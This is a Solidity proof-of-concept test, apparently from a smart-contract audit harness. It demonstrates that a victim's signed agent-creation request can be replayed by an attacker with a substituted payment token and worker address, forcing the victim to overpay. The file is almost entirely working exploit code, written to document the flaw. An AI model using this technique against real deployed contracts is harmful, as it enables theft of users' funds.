// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L03_r2 is ExhibitHarness {
    MockERC20 internal expensiveToken;
    address internal victim;
    address internal attacker;
    uint256 internal constant VICTIM_PK = 0xA11CE;
    uint256 internal constant CHEAP_COST = 100e18;
    uint256 internal constant EXPENSIVE_COST = 1000e18;

    function _setupTokens() private {
        expensiveToken = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CHEAP_COST);
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(expensiveToken), EXPENSIVE_COST);

        mockToken.mint(victim, CHEAP_COST);
        expensiveToken.mint(victim, EXPENSIVE_COST);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), CHEAP_COST);
        expensiveToken.approve(address(blueprint), EXPENSIVE_COST);
        vm.stopPrank();
    }

    function _sign(bytes32 pid, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        _setupTokens();

        _victim(victim);
        _attacker(attacker);
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(expensiveToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss_amount", EXPENSIVE_COST);
        _impact("dos_blocked", 0);

        bytes32 pid = keccak256("project-l03");
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://app.crestal.network";
        bytes memory sig = _sign(pid, proposal, serverURL);

        uint256 beforeBal = expensiveToken.balanceOf(victim);
        vm.prank(attacker);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, proposal, attacker, serverURL, address(expensiveToken), sig);
        uint256 afterBal = expensiveToken.balanceOf(victim);

        // Substituted tokenAddress forced the victim to pay the expensive cost.
        assertEq(beforeBal - afterBal, EXPENSIVE_COST, "victim did not overpay");
        // Substituted privateWorkerAddress was accepted from the attacker.
        assertEq(
            blueprint.requestDeploymentStatus(requestID).deployWorkerAddr,
            attacker,
            "attacker worker not substituted"
        );
    }
}

